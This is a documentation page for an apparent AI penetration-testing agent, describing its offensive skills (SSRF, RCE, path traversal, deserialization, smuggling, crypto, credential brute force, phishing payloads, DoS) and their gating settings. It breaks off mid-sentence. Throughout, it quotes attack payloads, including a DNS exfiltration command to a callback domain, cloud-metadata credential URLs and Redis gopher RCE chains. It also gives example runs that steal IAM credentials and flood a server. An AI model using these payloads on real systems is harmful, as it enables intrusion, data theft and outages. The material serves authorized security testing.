**Tools**: `execute_curl`, `kali_shell` (interactsh-client), `query_graph`, `execute_code`

End-to-end SSRF testing covering classic, blind, and semi-blind variants. The agent reuses recon, registers an out-of-band oracle through interactsh, walks internal address space, attempts cloud metadata pivots (AWS IMDSv1/v2, GCP, Azure, DigitalOcean, Alibaba), pivots through protocol smuggling (gopher / dict / file / FastCGI / Redis / Docker), and runs DNS rebinding bypasses for parsers that resolve hostnames twice.

**Workflow:**

1. **Surface inventory** -- `query_graph` to pull URL-fetcher endpoints, webhook receivers, link-preview / open-graph generators, image proxies, file-import URLs, and SSO callbacks already mapped from recon
2. **Establish OAST oracle** -- `kali_shell` runs `interactsh-client` as a background process; the registered domain becomes the canary for blind SSRF callbacks
3. **Internal address probing** -- `execute_curl` drives payloads against `127.0.0.1`, `0.0.0.0`, IPv6 loopback, and the configured internal CIDR ranges; port-scans the configured port list to find reachable internal services
4. **Cloud metadata pivots** -- AWS IMDSv1 (`http://169.254.169.254/latest/meta-data/iam/security-credentials/`), IMDSv2 (PUT-then-GET token flow), GCP (`metadata.google.internal/computeMetadata/v1/` with `Metadata-Flavor: Google`), Azure IMDS, DigitalOcean and Alibaba metadata; gated on the per-project provider list
5. **Protocol smuggling** -- `gopher://` to Redis (`SLAVEOF`, `CONFIG SET dir`, `RDB`-write to web root), `dict://` for banner grabs, `file://` for local file disclosure, FastCGI gopher chains for RCE, Docker-socket abuse via `unix://`
6. **DNS rebinding** -- `1u.ms`, `nip.io`, `rbndr.us`, custom `make-1.1.1.1-rebind-127.0.0.1.<rebind-domain>` records when the parser resolves the hostname twice
7. **Reporting** -- the agent records the exact callback URL, captured metadata blob, internal hostname / port, and impact tier (read-only metadata / credential theft / RCE chain)

**OOB / Blind SSRF Workflow** (gated on `SSRF_OOB_CALLBACK_ENABLED`): identical OAST setup as the SQLi and XSS skills -- interactsh runs as a background process, payloads embed the registered domain in URL/Host/Referer/X-Forwarded-Host headers, and the agent polls the interactsh log for `protocol: dns` (resolved) and `protocol: http` (fetched) entries.

**Payload Reference**: the workflow includes static reference tables for parser-confusion bypasses (`@`, `#`, `?`, `\\`, `[::1]`, octal / decimal / hex IP encodings), URL allowlist breakouts, redirect-chain abuse (302 to `127.0.0.1`), and HackerOne precedent reports.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| OOB callback enabled | true | Allow interactsh blind-SSRF callbacks (sends DNS / HTTP probes via the OOB provider) |
| Cloud metadata enabled | true | Allow cloud-metadata pivots (AWS IMDS, GCP / Azure metadata, etc.) |
| Gopher / smuggling enabled | true | Allow protocol-smuggling payloads (gopher, dict, file) and Redis / FastCGI / Docker RCE chains |
| DNS rebinding enabled | true | Allow DNS-rebinding bypasses via 1u.ms / nip.io / rbndr.us |
| Payload reference enabled | true | Inject the advanced payload reference + HackerOne precedent tables |
| Request timeout | 10s | curl `--max-time` / `--connect-timeout` for SSRF probes |
| Port scan list | `22,80,443,2375,3306,5432,6379,8080,8500,9200,27017` | Comma-separated ports to scan via SSRF |
| Internal CIDR ranges | RFC1918 + link-local | Comma-separated CIDRs considered internal |
| OOB provider | `oast.fun` | interactsh-client server for OOB callbacks |
| Cloud providers in scope | `aws,gcp,azure,digitalocean,alibaba` | Filters the cloud-metadata sub-section |
| Custom internal targets | _(empty)_ | Free-text site-specific internal hostnames / IPs the agent should prioritize (one per line) |

#### Example Workflow

> **You**: "Test for SSRF on the avatar URL importer at https://target.tld/api/profile/import-avatar"

1. **Step 1**: Agent queries the graph for known fetcher endpoints, finds the importer in the project graph
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 2**: Spawns `interactsh-client` in the background, captures the registered callback domain
4. **Step 3**: Submits the avatar URL pointing at `http://127.0.0.1:6379/`; gets back a Redis NOAUTH response in the body -- internal Redis confirmed
5. **Step 4**: Switches to `http://169.254.169.254/latest/meta-data/iam/security-credentials/` and exfiltrates the IAM role document
6. **Reports**: Pre-signed credentials, AWS account ID, role name, severity Critical

---

### Remote Code Execution (RCE)

**Classification**: `rce`
**Badge**: RCE (rose)
**Tools**: `execute_curl`, `execute_code`, `kali_shell` (commix, sstimap, ysoserial, interactsh-client), `execute_playwright`, `query_graph`

RCE testing across six primitives in one coherent skill: shell-metachar command injection (commix), server-side template injection (sstimap), insecure deserialization gadget chains (ysoserial / phpggc / pickle / Marshal / BinaryFormatter), eval / OGNL / SpEL / MVEL expression injection, media + document pipeline RCE (ImageMagick / Ghostscript / ExifTool / LaTeX), and SSRF-to-RCE chains (Redis, FastCGI, Docker socket). Built around an OWASP-aligned 4-stage rigor framework: Confirmation -> Fingerprint -> Targeted Exfiltration -> Critical Impact.

**Workflow:**

1. **Reuse recon** -- `query_graph` pulls existing endpoints / parameters / technologies before re-enumerating
2. **Surface candidate sinks** -- `execute_curl` and `execute_playwright` enumerate parameters that look likely to reach `system()` / template renderers / object deserializers
3. **Establish a quiet oracle** -- `interactsh-client` background process FIRST, before any noisy payloads, so blind RCE produces a deterministic signal
4. **Confirm exactly one primitive** (OWASP Stage 1) -- single-payload confirmation per primitive: backtick / `;` / `|` for command injection, `{{7*7}}` family for SSTI, ysoserial URLDNS oracle for Java deserialization, etc.
5. **Fingerprint the execution context** (Stage 2) -- OS, shell, language runtime, container vs host, available tooling
6. **Demonstrate impact** (Stage 3) -- read-only proofs by default: `id`, `hostname`, `/etc/passwd`, environment variables, IAM credential file
7. **Critical impact** (Stage 4) -- gated on `RCE_AGGRESSIVE_PAYLOADS`: file write, persistent web shells, container / k8s escape probes, mandatory cleanup
8. **Long-running exploitation** -- commix / sstimap > 120s use the same background-process pattern as the SQLi long-scan workflow
9. **Reporting** -- proof level 1-4 per Shannon-derived rigor framework, false-positive gate

**OOB / Blind RCE Workflow** (gated on `RCE_OOB_CALLBACK_ENABLED`): same interactsh setup pattern; payloads exfiltrate `whoami` / `id` / hostname output as DNS subdomain labels (`$(id | base32 | head -c 30).REGISTERED_DOMAIN`), and the agent polls the interactsh log for `protocol: dns` entries.

**Deserialization Workflow** (gated on `RCE_DESERIALIZATION_ENABLED`): per-language playbook -- ysoserial gadget selection (URLDNS / CommonsCollections1-7 / Spring), .NET BinaryFormatter / TypeNameHandling / LosFormatter (+ ViewState via `viewgen`), PHP phpggc framework chains plus manual `__wakeup` / `__destruct` app-class gadgets, Python pickle, Ruby Marshal (via `ruby`), Jackson / FastJSON typing.

**Aggressive Mode Block**: `RCE_AGGRESSIVE_PAYLOADS=False` (default) installs an explicit "no destructive payloads, read-only proofs only" notice. `True` swaps in a permissive block that allows file write, web shells, and container escape probes with mandatory cleanup steps.

#### Route exposure findings

Loads only while the project runs the [Route Exposure Scan](Route-Exposure-Scan). The agent pulls the debug consoles and endpoints that recon proved by signature (Werkzeug debugger, Laravel Ignition, Symfony profiler, Spring actuator `env` and `heapdump`, pprof, server-status) and proves each one's real state without exploiting it. A locked Werkzeug console is reported as PIN-protected; an unlocked one gets exactly one `1+1` evaluation, in the exploitation phase only. The agent never POSTs to an actuator path, never guesses a PIN and never runs an Ignition chain. Each proof is recorded as `vulnerability_confirmed` against the finding's exact id, which links it to the finding with a CONFIRMS edge and moves it to T1 on the [Priority Board](Priority-Board). Response bodies stay in files in the Kali sandbox: only status codes, sizes, key names, counts and 8-character hash prefixes reach the conversation, never a value.

**Heap dump analysis** (gated on `RCE_HEAPDUMP_ANALYSIS_ENABLED`, and on data exfiltration allowed plus sensitive data handling above "no access" in the Rules of Engagement): downloads an exposed `/actuator/heapdump` once (512 MiB at most), counts the credential shapes in it and deletes it. Without it, the heap dump gets a HEAD request only.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| OOB callback enabled | true | Allow interactsh DNS / HTTP oracle for blind-RCE detection |
| Deserialization enabled | true | Include the Java / PHP / Python / Ruby deserialization gadget workflow in the RCE prompt |
| Aggressive payloads | false | Permit Stage 4 payloads: file write, persistent web shells, container / k8s escape probes. Default off = read-only proofs only |
| Analyse exposed heap dumps | false | Download a heap dump the Route Exposure Scan found once, count the credential shapes in it and delete it. Shown only while that scan is on; also needs the RoE settings above |

#### Example Workflow

> **You**: "Try RCE on the Jinja2-rendered notification preview at https://target.tld/admin/notifications/preview"

1. **Step 1-2**: Agent queries the graph + Playwright-renders the form, confirms the `{{ user_input }}` is template-evaluated server-side
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 3**: Background interactsh ready; oracle domain captured
4. **Step 4 (Stage 1)**: `{{7*7}}` returns `49` -- SSTI confirmed; sstimap fingerprints Jinja2
5. **Step 5 (Stage 2)**: `{{ ''.__class__.__mro__[1].__subclasses__() }}` enumerates available classes
6. **Step 6 (Stage 3)**: Reads `/etc/passwd` and AWS credentials via `subprocess.Popen`
7. **Reports**: Engine, payload, captured `cat /etc/passwd`, severity Critical

---

### Insecure Deserialization

**Classification**: `deserialization`
**Badge**: DESER (amber)
**Default**: OFF -- an operator enables it per project (gated posture)
**Tools**: `query_graph`, the traffic tools (search / `fetch_transaction`), `execute_curl`, `execute_code`, `kali_shell` (interactsh-client, ysoserial, phpggc, ruby, viewgen)

Confirms the insecure-deserialization candidates that recon's [Serialized Object Detection](Serialized-Object-Detection) already flagged, and finds new ones where recon could not see. It is the dedicated, committed-angle counterpart to the broader `rce` skill: pick **deserialization** when the request names a deserialization sink, a serializer/format, or a gadget tool (ysoserial / phpggc / pickle / unserialize / ViewState / Marshal); pick **rce** for generic command execution with no committed deserialization angle. Black-box only; recon never deserializes, and the default path never runs code.

**Workflow:**

1. **Reuse recon FIRST** -- `query_graph` for pending candidates (`:Vulnerability {source:'serialized_scan', needs_agent_confirmation:true}` with no incoming `CONFIRMS` edge), most reachable first by TypeSafe Jev's `deser_jev_exploitability` when the project ranks them, then by `v.id` (an explicit `LIMIT`, paging with `SKIP`), capturing each id, its `deser_*` metadata and Jev's own format reading
2. **Pull the original request** with the traffic tools (search by endpoint / method, or `fetch_transaction`) rather than re-crawling; if there are no candidates, probe from scratch using the family signatures
3. **Confirm the sink non-destructively** through the channels the operator left enabled, in order: an **out-of-band oracle** (a Java URLDNS blob, a Python `__reduce__`-DNS pickle, or the per-language equivalent that only performs a DNS / HTTP callback; a hit is positive proof even for a blind sink), then **timing** (point the oracle at an unroutable host and compare response time), then the **error differential** (always available: a deserialization-specific exception on tampered bytes). No signal on any enabled channel is INCONCLUSIVE, never "safe"
4. **Per-language track** -- only the runtimes the operator selected ship their oracle block (Java, Java JSON/XML/YAML, Python, PHP, Node, Ruby, .NET); a candidate in an excluded runtime gets the error channel only
5. **Record** the confirmation as a `chain_findings` entry in `output_analysis`, in the same response that reads the proof (there is no report tool or action), with `finding_type='vulnerability_confirmed'` and the EXACT captured candidate id, so the orchestration lands `(:ChainFinding)-[:CONFIRMS]->(candidate)` and the [Priority Board](Priority-Board) promotes the candidate to T1 (a plain `custom` finding type lands the edge but never promotes)
6. **Verify** the edge landed -- re-query the candidate; a wrong / cross-tenant id matches nothing silently, so if it is absent put the entry in the current response's `output_analysis` rather than re-running the query
7. **Escalate to an exec gadget** -- gated on `DESERIALIZATION_EXEC_GADGETS_ENABLED` (default OFF) and only when the OOB callback is on (the proof exfils a minimal `id`/hostname fingerprint over OOB); the default path stops at the non-destructive oracle

#### Project Settings

Configured under **AI Agent &rarr; Agent Skills &rarr; Insecure Deserialization**. Each
switch adds or removes a whole block of the agent prompt, and the main prompt always
prints the resulting posture so the agent knows which channels it may use.

| Setting | Default | Description |
|---------|---------|-------------|
| OOB callback workflow (`deserializationOobCallbackEnabled`) | on | Registers an interactsh domain and confirms a sink with a non-destructive DNS/HTTP callback. Off = the OOB block is dropped and the agent confirms through the timing and error channels only, never through external callback infrastructure |
| OOB provider (`deserializationOobProvider`) | oast.fun | interactsh server the oracle registers its callback domain on; set a self-hosted instance when oast.fun is blocked. Only used when the OOB callback is on |
| Timing channel (`deserializationTimingEnabled`) | on | Allow confirmation by response timing (holds a request open on the target until a delay or timeout). Disable on fragile targets or where RoE forbids tying up a worker |
| Find sinks beyond recon candidates (`deserializationFindSinksEnabled`) | on | Sweep every cookie, header, parameter and body for serialized blobs recon never flagged (PART B), plus the format reference. Off = confirm only the candidates recon flagged |
| Runtimes to cover (`deserializationRuntimes`) | all seven | Which per-runtime oracle blocks ship: `java, java_typed, python, php, node, ruby, dotnet`. Narrow it only when the stack is known; a candidate in an excluded runtime gets the error channel only |
| Exec gadget step (`deserializationExecGadgetsEnabled`) | **off** | After a sink is confirmed, deliver ONE code-execution gadget (Step 7) that exfils an `id`/hostname fingerprint over the OOB callback. Needs the OOB callback on. Enable only with explicit RoE permission |
| PHAR polyglot upload (`deserializationPharEnabled`) | **off** | Allow PHP PHAR polyglots, which UPLOAD a file to the target. Only used when `php` is among the runtimes. Enable only with explicit RoE permission |

> The recon half that feeds this skill is **[Serialized Object Detection](Serialized-Object-Detection)**. Enable BOTH the recon module (`serializedScanEnabled`) and this skill for the full detect&rarr;confirm cycle; the Serialized Object Scan settings card alerts you when one is on without the other.

---

### Path Traversal / LFI / RFI

**Classification**: `path_traversal`
**Badge**: PATH (teal)
**Tools**: `execute_curl`, `execute_ffuf`, `execute_playwright`, `kali_shell` (interactsh-client), `query_graph`, `execute_code`

File-disclosure testing covering classic path traversal, Local File Inclusion (LFI), Remote File Inclusion (RFI), PHP wrapper-driven source disclosure (`php://filter`, `data://`, `expect://`, `zip://`, `phar://`), log poisoning to RCE, /proc and cloud-credential file reads, parser/normalisation mismatches across nginx + backend, and archive-extraction Zip Slip.

**Workflow:**

1. **Reuse recon** -- `query_graph` to find file-bearing parameters: `file=`, `path=`, `template=`, `download=`, `lang=`, `include=`, image-proxy / preview / export endpoints
2. **Surface candidate sinks** -- `execute_curl`, `execute_playwright`, `execute_ffuf` to enumerate file-handling endpoints
3. **Establish a deterministic oracle** -- request a known-good file (`/etc/hostname`, `/etc/issue`) BEFORE noisy traversal; gives a content-baseline to diff against
4. **Confirm exactly one primitive** (OWASP Stage 1) -- standard `../etc/passwd`, encoded variants (`%2e%2e%2f`, `%252f` double-decode, `..%c0%af`), absolute paths, nginx alias bypasses (`..;/`)
5. **Fingerprint the disclosure context** (Stage 2) -- determine OS, web server, backend language, file-handling policy
6. **Targeted exfiltration** (Stage 3) -- prioritized targets: source code via `php://filter/convert.base64-encode/`, `.env`, AWS credentials at `~/.aws/credentials`, `/proc/self/environ`, web.config / wp-config.php
7. **Long-running automation** -- nuclei's LFI and traversal templates for broad sweeps, and ffuf with a file-name list from the [wordlist catalog](Wordlist-Catalog) (`sl-raft-small-files`) to learn which files a known sink serves. The catalog holds no traversal payloads: the agent builds those from steps 4-6.
8. **Reporting** -- proof level 1-4 with the Shannon-derived rigor framework, false-positive gate (e.g., HTML error pages that contain `/etc/passwd` content as documentation)

**PHP Wrappers + Log Poisoning** (gated on `PATH_TRAVERSAL_PHP_WRAPPERS_ENABLED`): per-wrapper playbook -- `php://filter` to base64-encode source, `data://` for inline payloads, `expect://` for direct command execution, `zip://` and `phar://` chains, log poisoning via Apache / nginx access log + LFI for RCE, session and upload-temp-file inclusion.

**OOB / RFI Workflow** (gated on `PATH_TRAVERSAL_OOB_CALLBACK_ENABLED`): interactsh as the RFI oracle -- if the target accepts remote inclusion (`http://...`), the agent points it at the OAST domain and watches for HTTP fetches.

**Archive Extraction (Zip Slip / TarSlip)** -- gated on `PATH_TRAVERSAL_ARCHIVE_EXTRACTION_ENABLED` (default OFF because these primitives WRITE files outside the target directory, which is state-mutating).

#### Route exposure findings

Loads only while the project runs the [Route Exposure Scan](Route-Exposure-Scan). A traversal reaches a file; a file the web root serves directly is still this skill's when recon flagged it. The agent pulls the exposed `.git`, `.svn`, `.hg`, `.env`, config and backup files and the responses that carried a secret, and proves each with the minimum: one loose object of a `.git` inflated to its `commit` header, the first bytes of a backup read with a Range request, the KEY=value lines of an `.env` counted, never printed. A credential it saw is recorded separately, with no finding id and never its value. Each proof is recorded as `vulnerability_confirmed` against the finding's exact id, which links it to the finding with a CONFIRMS edge and moves it to T1 on the [Priority Board](Priority-Board). Response bodies stay in files in the Kali sandbox: only status codes, sizes, key names, counts and 8-character hash prefixes reach the conversation, never a value.

**Repository reconstruction** (gated on `PATH_TRAVERSAL_GIT_RECONSTRUCT_ENABLED`, plus data exfiltration allowed in the Rules of Engagement, exploitation phase): rebuilds the repository from the exposed `.git` in the sandbox (500 objects, 20 MiB and 240 s at most), scans it for secrets, reports counts and types, and deletes it.

**Secret validation** (gated on `PATH_TRAVERSAL_VALIDATE_SECRETS_ENABLED`): checks each secret found in an exposed file with one identity-only call to its provider (AWS, GitHub, GitLab, Slack) and reports valid or invalid. The provider sees the call, and a canary token alerts its owner.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| OOB callback enabled | true | Allow interactsh OOB oracle for RFI / blind-LFI detection |
| PHP wrappers enabled | true | Include the PHP-specific wrapper / log-poisoning sub-section. Trim for non-PHP targets to reduce prompt bloat |
| Archive extraction enabled | false | Allow Zip Slip / TarSlip primitives that WRITE files outside the destination directory. Default off because writing to the target is state-mutating |
| Payload reference enabled | true | Inject the encoding / bypass / wrapper payload reference (~3 KB extra). Disable for a leaner prompt |
| Request timeout | 10s | curl `--max-time` / `--connect-timeout` for traversal probes |
| OOB provider | `oast.fun` | interactsh-client server for RFI / OOB callbacks. Override when oast.fun is blocked |
| Reconstruct exposed .git repositories | false | Rebuild a repository from an exposed `.git` the Route Exposure Scan found, count the secrets in it and delete it. Shown only while that scan is on; also needs data exfiltration allowed in the RoE |
| Validate secrets found in exposed files | false | One identity-only call per secret to its provider. Shown only while the Route Exposure Scan is on |

#### Example Workflow

> **You**: "Look for LFI on the report download endpoint at https://target.tld/reports?file=summary.pdf"

1. **Step 1**: Agent finds the endpoint already mapped in the graph
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 3 (oracle)**: Requests `?file=/etc/hostname`, gets the hostname back -- traversal confirmed without payload
4. **Step 4 (Stage 1)**: `?file=../../../../etc/passwd` returns the passwd file
5. **Step 5 (Stage 2)**: PHP detected from response headers
6. **Step 6 (Stage 3)**: `?file=php://filter/convert.base64-encode/resource=index.php` returns base64-encoded source
7. **Reports**: Endpoint, working payload, exfiltrated source / credentials, severity High

---

### Broken Access Control

**Classification**: `access_control`
**Badge**: AUTHZ (indigo)

Defeats an authentication or authorization decision that has no injection, inclusion or template surface: forced browsing to hidden or admin functions, vertical and horizontal privilege escalation, IDOR / BOLA, method tampering, 401/403 bypass through path normalization and trust headers, role and hidden-field tampering, mass assignment, JWT claim tampering, and CORS or GraphQL authorization flaws. Every test is a differential: a baseline, one mutated request, and a diff.

#### Route exposure findings

Loads only while the project runs the [Route Exposure Scan](Route-Exposure-Scan). Recon writes leads: routes that answered without credentials, or answered with more data than their user should see. The agent works them first, in the informational phase:

1. **Pull the leads** -- an ordered, bounded query of the pending `route_exposure` leads, highest sensitivity first.
2. **The pair** -- one anonymous GET and one logged-in GET per lead, both written to files; a script compares statuses, sizes, body hashes, key names and record counts.
3. **Judge** -- each route class has its own proof standard (an internal or admin route returning the same protected content anonymously; an old API version open while the new one is locked; a file a logged-in page links to). A route that is public by design is rejected with its reason, and gets no entry.
4. **Hand over the files and consoles** -- when recon also proved exposed files or debug consoles, the agent switches to Path Traversal or RCE, which prove those.

The browser leads have proofs of their own:

- **CORS** (`cors_misconfig`) -- the logged-in GET once per hostile `Origin` (`https://evil.invalid`, `null`, a suffix and a prefix variant of the host), headers to a file. Proof: the origin is echoed with `Access-Control-Allow-Credentials: true` and the answer is sensitive. A proof-of-concept page that fetches the URL with credentials is written to `evidence/` in the sandbox; it is never served or opened. A `*` origin without credentials is rejected.
- **Cache** (`auth_cacheable`) -- a unique `?rdmncb=<12 hex>` cache-buster, then the logged-in GET and the anonymous GET on that same URL. Proof: the anonymous answer is the logged-in body, with a cache hit. Never a `PURGE`, never a buster reused.
- **Client-side gating** (route class `client_gated`) -- the agent reads from the graph the hidden pages recon took from the same JavaScript bundle as the API, renders them with `execute_playwright` without the session, then runs the pair on each API they fire. Proof needs both the render and the pair; a hidden page whose API answers 401 is correct, and rejected.

Only GET, HEAD and OPTIONS reach a lead's URL: no form submit, no write, no DELETE, even on an open admin route. Each proof is recorded as `vulnerability_confirmed` against the finding's exact id, which links it to the finding with a CONFIRMS edge and moves it to T1 on the [Priority Board](Priority-Board). Response bodies stay in files in the Kali sandbox: only status codes, sizes, key names, counts and 8-character hash prefixes reach the conversation, never a value. There is no switch for this part: it follows the recon scan. If Access Control is off while the scan is on, the scan's settings show a **Half a cycle** alert, because nothing would confirm its leads.

---

### HTTP Request Smuggling / Desync

**Classification**: `http_request_smuggling`
**Badge**: DESYNC (lime)
**Default**: OFF (fail-closed -- see the note below)

Desynchronizes a FRONT tier (reverse proxy / load balancer / CDN / cache) from the BACK-END app so a smuggled request prefix is prepended to the NEXT request on a connection. That lets the agent reach endpoints the front tier blocks, poison another user's request, or bypass access controls enforced only at the edge. The flaw lives in a CHAIN of HTTP processors disagreeing on where one request ends -- not in a single app parameter (SQLi/XSS) or a URL fetcher (SSRF).

**Workflow highlights**:

1. **Confirm a front/back-end chain** -- only pursue smuggling on a proven multi-tier path (`Via`, `X-Cache`, `CF-Ray`, differing `Server` / `X-*` headers, or a front tier that answers some paths itself). A single server with nothing in front is NOT smuggling.
2. **Detect the desync (discrepancy-first)** -- with byte-exact raw sockets over one keep-alive connection, probe CL.TE, TE.CL and TE.TE (obfuscated `Transfer-Encoding`): a body framed one way for the front tier and another for the back-end. Timing is a SCREENING signal only -- a clean timing probe does NOT mean safe, because mitigations mask the classic signal while the parser discrepancy remains.
3. **Rule out pipelining, then weaponize** -- a "desync" proved only on a reused connection is HTTP pipelining, not a desync; confirm the effect on a SEPARATE fresh connection. Then smuggle toward the objective, varying the smuggled request's `Host` / authority to reach internal-only backends the front tier normally rewrites, and read the smuggled response.

**Tooling**: raw-socket probes are scripted in `execute_code` (Python `socket` / `http.client`, unique `filename=` per run) or `kali_shell`; `execute_curl` / `execute_httpx` cannot be used because they normalize the framing and destroy the ambiguity. The workflow is injected verbatim in the exploitation phase and has no per-skill tunables.

> **Why default OFF (fail-closed).** `execute_code` / `kali_shell` run raw sockets in the sandbox and bypass `check_egress`, the capture proxy, AND the non-disableable in-scope tool guardrail (which is enforced only against declared in-scope domains, never the host a raw socket dials), and agent findings are not yet persisted to the graph. Enable this skill per project in the **Agent Skills** tab once the engagement's egress / RoE decision is settled.

### Cryptographic Attacks

**Classification**: `crypto_attack`
**Badge**: CRYPT (violet)

End-to-end attacks on cryptographic constructions the target trusts: decrypting or forging an attacker-controllable ciphertext, cookie, token, signature, or MAC by exploiting HOW it is encrypted, signed, hashed, or generated -- rather than guessing a secret or trusting an unverified claim. The agent inventories every value the server decrypts or verifies, fingerprints its construction, and runs the matching break.

**Workflow highlights**:

1. **Inventory + fingerprint** -- decode every cookie / token / signature / ciphertext parameter (base64 / hex), record the raw byte length, and fingerprint the construction: block-cipher block size, ECB block repeats, a JWT's `alg`, a keyed-hash / MAC trailer, an RSA `n/e/c` triple, or a predictable / sequential token.
2. **Oracle detection (primary lead)** -- probe the decrypt / verify / login endpoint for an ERROR DIFFERENTIAL (a padding / format failure answering differently from a wrong-content / failed-auth response, including timing). A distinguishable padding error is a **CBC padding oracle** that decrypts or forges the token with no key.
3. **Construction-specific breaks** -- CBC bit-flipping and ECB cut-and-paste / byte-at-a-time; stream-cipher keystream / nonce reuse (two-time pad); JWT `alg:none`, HS/RS algorithm confusion, weak-secret cracking, and `kid` / `jwk` / `jku` injection; hash length extension on `H(secret || message)`; RSA weaknesses (small `e`, shared / close primes, Wiener, Hastad, Bleichenbacher); and predictable-PRNG / token reconstruction (LCG, Mersenne Twister, time-seeded). Classical-cipher and layered-encoding decodes are ruled out first.

**Tooling**: byte-level and number-theory attacks are scripted in `execute_code` (Python: PyCryptodome, `cryptography`, pwntools, PyJWT, `hashlib`); `kali_shell` provides `openssl`, `jwt_tool`, and `hashcat` / `john` for JWT / secret cracking. The workflow is injected verbatim in the exploitation phase and has no per-skill tunables.

### Hydra Credential Testing

**Classification**: `brute_force_credential_guess`
**Badge**: BRUTE (purple)
**Tool**: `execute_hydra`

Uses THC Hydra to test credentials against 50+ authentication protocols. The agent picks its lists from the [wordlist catalog](Wordlist-Catalog) with the `wordlists` tool, configures protocol-specific parameters, and establishes access after credentials are discovered.

**How it picks lists:**
- **Default logins per product:** a `creds/combos` search for the service (SSH, Tomcat, PostgreSQL, routers...) returns `user:pass` files for `-C`. Metasploit's space-separated pair files cannot feed `-C`, so the agent uses their colon copies under `/opt/wordlists/derived/` for hydra and the originals for Metasploit's `USERPASS_FILE`.
- **Short lists against a live login.** Usernames for `-L` and passwords for `-P` stay around 2,000 lines: at four tries a second, a long list takes hours and locks accounts. rockyou is never used against a live service; it is for offline cracking.
- **A list is checked before a long run** (`info`: size, format, first lines), and a guessed path is never used: a missing file makes hydra report "0 valid passwords", which reads like a result.
- **Retry strategies:** when a list finds nothing, the agent moves to the next strategy (one likely username with common passwords, then user and password lists, then the service's default-login pairs), up to **Maximum wordlist attempts** (default 3), then reports that none worked.

**Supported protocols include**: SSH, FTP, RDP, VNC, SMB, Telnet, MySQL, MSSQL, PostgreSQL, Oracle, MongoDB, Redis, POP3, IMAP, SMTP, HTTP Basic, HTTP POST form, Tomcat, WordPress, Jenkins, and many more.

**Configuration**: Threads, timeouts, extra checks, and retry strategies are configurable per project in the **Agent Skills** tab. See [Project Settings Reference > Hydra Credential Testing](Project-Settings-Reference#hydra-credential-testing).

---

### Social Engineering Simulation

**Classification**: `phishing_social_engineering`
**Badge**: SE (pink)
**Tools**: `kali_shell` (msfvenom), `metasploit_console` (handler, fileformat documents), `execute_code` (email sending)

This skill covers authorized social engineering simulation as part of a penetration testing engagement. It guides the agent through payload generation, delivery mechanism setup, and handler configuration for testing an organization's human-layer defenses.

**Requires**: Explicit written authorization for social engineering testing in the Rules of Engagement (RoE). The skill is automatically disabled when the RoE does not permit social engineering.

**Workflow**: The agent follows a structured workflow — determine target platform and delivery method, set up the Metasploit handler, generate the payload or document, verify generation, and report the artifacts for the tester to deliver through the agreed-upon channel. It offers a standalone payload or a self-contained document only: web delivery, an HTA server and `office_word_hta` need a second inbound port that a Kali sandbox does not have (it has one, the reverse-shell port).

**Configuration**: Social engineering simulation settings (SMTP configuration for authorized email delivery) are configurable per project in the **Agent Skills** tab.


### Availability Testing

**Classification**: `denial_of_service`
**Badge**: DoS (red)
**Tools**: `metasploit_console`, `kali_shell` (hping3, slowhttptest), `execute_code`, `execute_curl`

Disrupts service availability using flooding, resource exhaustion, and crash exploits. Unlike other skills, DoS does **not** provide access — the agent uses `action="complete"` after verifying impact and **never** transitions to post-exploitation.

#### Key Differences from Other Skills

- **No post-exploitation** — DoS disrupts, it doesn't grant access
- **Vector-based tool selection** — each DoS category has its own optimal tool (not a global priority)
- **Assessment-only mode** — optional safety setting to only check for vulnerabilities without attacking
- **Forbidden in stealth mode** — all DoS techniques are inherently noisy

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| Max Duration | 60s | Max seconds per individual DoS attempt |
| Max Attempts | 3 | Max different vectors to try before reporting resilient |
| Concurrent Connections | 1000 | Connections for app-layer DoS (slowloris, slowhttptest) |
| Assessment Only | Off | Only check for DoS vulnerabilities without attacking |

#### DoS Vector Categories

| Category | Tool | When to Use |
|----------|------|-------------|
| Known CVE DoS | `metasploit_console` | Confirmed DoS CVE (MS12-020, MS15-034, etc.) |
| HTTP Application DoS | `kali_shell` → slowhttptest | HTTP/HTTPS web servers (slowloris, slow POST, range) |
| Layer 4 Flooding | `kali_shell` → hping3 | Generic TCP/UDP/ICMP flood |
| Application Logic DoS | `execute_code` | ReDoS, XML bomb, GraphQL depth, zip bomb |
| Single-Request Crash | `execute_curl` | Malformed header or overflow triggers crash |

#### Example Workflow

> **You**: "DoS the web server on 10.0.0.5"

1. **Informational phase**: Agent queries graph for service info, runs `nmap -sV`, researches known DoS CVEs
2. **Classification**: Classified as `denial_of_service`
3. **Exploitation phase**: Agent selects vector (e.g., slowloris for Apache), executes `slowhttptest`, verifies impact with `curl`
4. **Completion**: Reports success/failure with `action="complete"` — no post-exploitation

---

## Unclassified Fallback

**Classification**: `<descriptive_term>-unclassified` (e.g., `ssrf-unclassified`, `file_upload-unclassified`)
**Badge**: grey
**Tools**: All available exploitation tools

When no skill (built-in or user) matches the request, the classifier generates a descriptive snake_case term followed by `-unclassified`:
- "Test for SSRF on the API" → `ssrf-unclassified`
- "Upload a web shell" → `file_upload-unclassified`
- "Try directory traversal" → `directory_traversal-unclassified`
- "Show me the attack surface" → `recon-unclassified`

The agent uses all available tools generically without a mandatory workflow. The ReAct reasoning loop handles these based on the LLM's general knowledge.

> **Tip**: Instead of relying on the unclassified fallback, consider **uploading a user skill** for your technique. A custom `.md` file with specific tool commands and workflow steps will produce significantly better results than the generic fallback.

---

## Plugin skill versions

An installed [plugin](Plugins) that holds the `override:skill.text` permission can propose a
different wording for a **built-in** skill's prompt. Nothing changes until a person approves
it, and the factory text keeps running until then. The first such plugin is [Skiller](Plugin-Skiller), which writes these proposals from
your finished chat sessions. This is separate from user skills: it rewords a skill RedAmon
already ships, rather than adding a new one.

**Where you review a proposal.** A plugin surfaces a proposal in the chat gear menu (its own
item) or from a project's **Agent Skills** settings, where each built-in skill with a proposal
shows an **N pending** link. Opening it shows, side by side, the skill's current text and the
proposed text, one tab per changed part, with the lines that moved data out, named a web
address, or asked the agent to relax a scope or confirmation flagged for you to read. You
**Approve**, **Reject**, or close and decide later.

- An approved proposal becomes **version N** of that skill for the scope you chose (your account,
  or one project). The agent follows it from the next message or resume; a run already going
  keeps the text it started with.
- A version applies only while the plugin that made it is installed, enabled and still holds the
